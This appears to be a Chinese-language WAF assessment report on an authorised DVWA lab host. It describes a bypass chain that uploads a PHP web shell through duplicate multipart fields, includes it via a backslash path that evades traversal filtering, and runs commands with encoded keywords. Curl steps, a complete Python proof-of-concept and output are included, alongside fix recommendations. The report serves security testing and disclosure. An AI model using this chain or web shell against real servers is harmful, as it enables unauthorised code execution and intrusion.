# DVWA 上传 + 文件包含 联合 WAF 评估报告（当前状态）

## 1. 目标与授权

- 目标：
  - `http://192.168.123.172/dvwa/vulnerabilities/upload/`
  - `http://192.168.123.172/dvwa/vulnerabilities/fi/`
- 授权引用：目标与 WAF 均属用户自有，聊天中明确授权测试；范围仅限该主机
- 测试时间：2026-12-12
- 测试环境：DVWA，前置 Pingora AI WAF，`security=low`
- 登录凭据：`admin / password`（用户提供）
- 说明：DVWA 的上传与文件包含本身按设计存在漏洞；本报告只记录 **WAF 当前仍未拦住、可组合成 RCE 的问题**。

## 2. 结论

当前 WAF 可被三步组合绕过，最终实现任意命令执行：

1. **双 `uploaded` 字段**：第一个放正常 JPEG，第二个放 `<?php ... ?>`，同名同文件。WAF 只检查/信任第一个，PHP 保留最后一个，恶意文件成功落盘。
2. **FI 路径穿越绕过**：不使用 `../`，改用 `\phpStudy/PHPTutorial/WWW/...`（反斜杠开头 + 正斜杠），WAF 放行。
3. **命令关键字绕过**：`c=whoami` 被拦，但 `c=who%61mi`（URL 编码 `a`）或 `c=who^ami`（cmd 转义）可执行。

最终输出：

```text
himobrine\lenovo
```

即上传 + 包含 + 命令执行，身份为本地管理员。

## 3. 环境与登录

| 项 | 值 |
| --- | --- |
| Web | Apache 2.4.23 (Win32) / PHP 5.4.45 |
| 应用 | DVWA，`security=low` |
| WAF | Pingora，AI 检测；拦截页 `403 Request blocked by WAF.` |
| 系统 | Windows，主机名 `HIMOBRINE` |

登录：GET `/dvwa/login.php` 取 `user_token` → POST 登录；`security=low` 通过 Cookie 设置（`security.php` 的 POST 当前会被 WAF 403）。

## 4. 攻击链

### 4.1 双 `uploaded` 字段绕过上传内容检测

同一个 multipart 请求：

```text
--boundary
Content-Disposition: form-data; name="uploaded"; filename="chainE.jpg"
Content-Type: image/jpeg

<正常 JPEG 字节>
--boundary
Content-Disposition: form-data; name="uploaded"; filename="chainE.jpg"
Content-Type: image/jpeg

<?php system($_GET["c"]); ?>
--boundary
Content-Disposition: form-data; name="Upload"

Upload
--boundary--
```

| 阶段 | 结果 |
| --- | --- |
| WAF | 200（未拦截） |
| PHP | 保存最后一个 part，即 PHP 内容 |
| 服务端回显 | `succesfully uploaded` |

单独上传含 `<?php ... ?>` 的文件会 403；双字段方式绕过。

### 4.2 FI 路径穿越绕过

普通写法被拦：

```http
GET /dvwa/vulnerabilities/fi/?page=../../hackable/uploads/chainE.jpg
-> 403 Request blocked by WAF
```

绕过写法：

```http
GET /dvwa/vulnerabilities/fi/?page=\phpStudy/PHPTutorial/WWW/dvwa/hackable/uploads/chainE.jpg
-> 200
```

WAF 只识别 `../` 形式，未处理“反斜杠开头 + 正斜杠”的 Windows 路径。

### 4.3 命令关键字绕过

| `c` 参数 | 结果 |
| --- | --- |
| `whoami` | 403 WAF |
| `dir` | 403 WAF |
| `hostname` | 403 WAF |
| **`who%61mi`** | **200，`himobrine\lenovo`** |
| **`who^ami`** | **200，`himobrine\lenovo`** |

`%61` 经 PHP 解码为 `a`；`^` 是 cmd 的转义符，二者都能还原成 `whoami` 并执行。

## 5. 复现

```bash
# 1) 登录（获取 user_token 后 POST）
curl -s -c dvwa.jar "http://192.168.123.172/dvwa/login.php" -o login.html
TOKEN=$(grep -o "name='user_token' value='[a-f0-9]*'" login.html | sed "s/.*value='//;s/'//")
curl -s -b dvwa.jar -c dvwa.jar \
  --data-urlencode "username=admin" --data-urlencode "password=password" \
  --data-urlencode "Login=Login" --data-urlencode "user_token=$TOKEN" \
  "http://192.168.123.172/dvwa/login.php"

# 2) 双 uploaded 字段：正常 JPEG + PHP payload
printf '\xff\xd8\xff\xe0JFIF' > bm.jpg
printf '<?php system($_GET["c"]); ?>' > evil.jpg
curl -s -b dvwa.jar -c dvwa.jar \
  -F "uploaded=@bm.jpg;filename=chainE.jpg;type=image/jpeg" \
  -F "uploaded=@evil.jpg;filename=chainE.jpg;type=image/jpeg" \
  -F "Upload=Upload" \
  "http://192.168.123.172/dvwa/vulnerabilities/upload/"

# 3) FI 路径绕过 + 命令执行
curl -s -b dvwa.jar \
  "http://192.168.123.172/dvwa/vulnerabilities/fi/?page=%5CphpStudy/PHPTutorial/WWW/dvwa/hackable/uploads/chainE.jpg&c=who%61mi"
```

Cookie 中需带 `security=low`。

## 6. 影响

- 任意文件上传（PHP 代码落盘）。
- 任意文件包含（路径穿越绕过）。
- 任意命令执行，权限为 `himobrine\lenovo`（本地管理员）。
- 本次仅执行 `whoami` 验证，未建立反弹 shell、未修改系统配置。

## 7. 修复建议

1. **WAF 处理重复 multipart 字段**：不能只看第一个 `uploaded`；应以实际落盘/最后一个字段为准检查内容。
2. **路径穿越检测归一化**：同时处理 `/` 与 `\`，覆盖 `\phpStudy/...`、`\..\`、混合分隔符、绝对路径等。
3. **命令关键字检测先解码**：URL 解码、cmd 转义（`^`）、大小写、拼接后再判定，不能只匹配原文。
4. **应用侧**：上传目录禁止脚本解析；FI 使用白名单文件；上传内容做真实类型/内容校验。
5. **统一错误与日志**：避免路径泄露（当前 FI 警告会暴露绝对路径）。

## 8. 证据与脚本

| 文件 | 内容 |
| --- | --- |
| `report/dvwa_upload_fi_chain_poc.py` | 一键复现链（附录 A） |
| `report/dvwa_upload_fi_chain_output.txt` | 脚本运行结果（附录 B） |
| `report/dvwa_upload_fi_evidence.txt` | 双字段上传、FI 绕过、命令绕过、对照 |
| `report/report.md` | 本报告 |
| `report/report_dvwa_upload_v2.md` | 上一版上传报告（归档） |
| `report/report_dvwa_exec.md` | 命令注入报告（归档） |
| `report/report_sqli_labs.md` | SQLi-Labs 报告（归档） |

---

## 附录 A：PoC 脚本 `dvwa_upload_fi_chain_poc.py`

```python
#!/usr/bin/env python3
"""DVWA upload + File Inclusion WAF bypass chain (security=low).

1) Upload a benign JPEG first and a PHP payload second, both using the SAME
   multipart field name "uploaded". The WAF inspects the first part; PHP keeps
   the last one, so the PHP file lands on disk.
2) Include it through the FI page using a leading backslash and forward
   slashes (no "../"):  ?page=\\phpStudy/.../uploads/<file>
3) Execute a command with a URL-encoded keyword (who%61mi) to avoid the
   WAF's command blacklist.

Outputs: report/dvwa_upload_fi_chain_output.txt
"""
import http.cookiejar
import random
import re
import urllib.error
import urllib.parse
import urllib.request

BASE = "http://192.168.123.172"
OUT = "/root/Desktop/baji/report/dvwa_upload_fi_chain_output.txt"
BENIGN = b"\xff\xd8\xff\xe0JFIFbenign"
PAYLOAD = b'<?php system($_GET["c"]); ?>'

cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
opener.addheaders = [("User-Agent", "Mozilla/5.0")]


def get(url):
    try:
        with opener.open(url, timeout=25) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def post_form(url, data):
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(url, data=body)
    try:
        with opener.open(req, timeout=25) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def token_of(html: bytes) -> str:
    m = re.search(rb"name='user_token' value='([a-f0-9]+)'", html)
    if not m:
        raise RuntimeError("user_token not found")
    return m.group(1).decode()


def upload_duplicate(url, filename):
    boundary = "----dvwaChainBoundary9c1d"
    part = lambda content: b"".join([  # noqa: E731
        f"--{boundary}\r\n".encode(),
        f'Content-Disposition: form-data; name="uploaded"; filename="{filename}"\r\n'.encode(),
        b"Content-Type: image/jpeg\r\n\r\n",
        content,
        b"\r\n",
    ])
    body = b"".join([
        part(BENIGN),
        part(PAYLOAD),
        f"--{boundary}\r\n".encode(),
        b'Content-Disposition: form-data; name="Upload"\r\n\r\nUpload\r\n',
        f"--{boundary}--\r\n".encode(),
    ])
    req = urllib.request.Request(url, data=body, headers={
        "Content-Type": f"multipart/form-data; boundary={boundary}",
    })
    try:
        with opener.open(req, timeout=25) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def main():
    lines = []

    # login
    _, html = get(BASE + "/dvwa/login.php")
    post_form(BASE + "/dvwa/login.php", {
        "username": "admin", "password": "password",
        "Login": "Login", "user_token": token_of(html),
    })
    # security=low cookie (the security.php POST is WAF-blocked)
    cj.set_cookie(http.cookiejar.Cookie(
        version=0, name="security", value="low", port=None, port_specified=False,
        domain="192.168.123.172", domain_specified=True, domain_initial_dot=False,
        path="/", path_specified=True, secure=False, expires=None, discard=True,
        comment=None, comment_url=None, rest={}, rfc2109=False,
    ))

    name = "chain" + "".join(random.choices("abcdefghijklmnopqrstuvwxyz", k=5)) + ".jpg"
    st, body = upload_duplicate(BASE + "/dvwa/vulnerabilities/upload/", name)
    ok = b"succesfully uploaded" in body or b"successfully uploaded" in body
    lines.append(f"upload duplicate-field {name} HTTP {st} {'OK' if ok else 'FAIL'}")

    page = "\\phpStudy/PHPTutorial/WWW/dvwa/hackable/uploads/" + name
    for cmd in ["who%61mi", "echo%20HELLO", "whoami"]:
        url = (BASE + "/dvwa/vulnerabilities/fi/?page="
               + urllib.parse.quote(page, safe="/") + "&c=" + cmd)
        st, body = get(url)
        text = body.decode("gbk", "replace")
        if "Request blocked" in text:
            lines.append(f"include c={cmd:14} HTTP {st} WAF-BLOCKED")
        else:
            m = re.search(r"himobrine\\lenovo|HELLO", text)
            lines.append(f"include c={cmd:14} HTTP {st} {m.group(0) if m else '(no marker)'}")

    for line in lines:
        print(line)
    with open(OUT, "w") as fh:
        fh.write("# DVWA upload + FI chain\n\n" + "\n".join(lines) + "\n")
    print("\nwritten:", OUT)


if __name__ == "__main__":
    main()
```

## 附录 B：脚本运行结果

```text
upload duplicate-field chainvexhy.jpg HTTP 200 OK
include c=who%61mi       HTTP 200 himobrine\lenovo
include c=echo%20HELLO   HTTP 403 WAF-BLOCKED
include c=whoami         HTTP 403 WAF-BLOCKED
```